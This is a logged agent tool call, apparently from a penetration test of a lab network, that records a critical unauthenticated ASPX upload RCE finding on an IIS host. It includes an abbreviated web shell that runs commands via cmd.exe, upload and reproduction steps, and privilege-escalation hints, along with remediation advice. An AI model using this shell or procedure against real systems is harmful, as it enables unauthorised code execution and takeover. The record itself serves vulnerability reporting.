# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"GET /upload/s1.aspx?c=whoami 返回 OUT:iis apppool\\defaultapppool；c=hostname 返回 castelblack；c=whoami /priv 显示 SeImpersonatePrivilege Enabled。","parameter":"FileUpload1 (multipart 文件上传)","payload":"s1.aspx：\u003c%@ Page Language=\"C#\" %\u003e\u003c%@ Import Namespace=\"System.Diagnostics\" %\u003e...Request[\"c\"]...Process.Start(cmd.exe /c c)...","reproduction":"1) GET http://192.168.56.22/Default.aspx 提取 __VIEWSTATE/__EVENTVALIDATION；2) POST multipart 到 /Default.aspx，字段 FileUpload1 上传 .aspx 文件，响应 Label1 提示 “s1.aspx has been uploaded.”；3) GET /upload/s1.aspx?c=whoami 返回 iis apppool\\defaultapppool。","severity":"critical","solution":"上传目录禁止脚本执行（\u003clocation\u003e 中设置 handler 仅静态文件），限制上传扩展名白名单，上传文件重命名为非可执行后缀并存储在 Web 根外，应用池改用低权限账户并禁用 SeImpersonate。","summary":"SRV02 CASTELBLACK 的 IIS 上传页面 http://192.168.56.22/Default.aspx 允许未认证用户向 upload/ 目录上传任意文件，且该目录直接执行 ASPX，导致无需凭证的远程代码执行（iis apppool\\defaultapppool）；结合 SeImpersonatePrivilege 可进一步提至 SYSTEM，是本次攻击链的入口点。","target":"http://192.168.56.22/Default.aspx","title":"SRV02 IIS 匿名文件上传导致未授权 RCE / Unauthenticated ASPX Upload RCE","type":"rce"},"identifier":"risk_srv02_iis_upload_rce"}
```

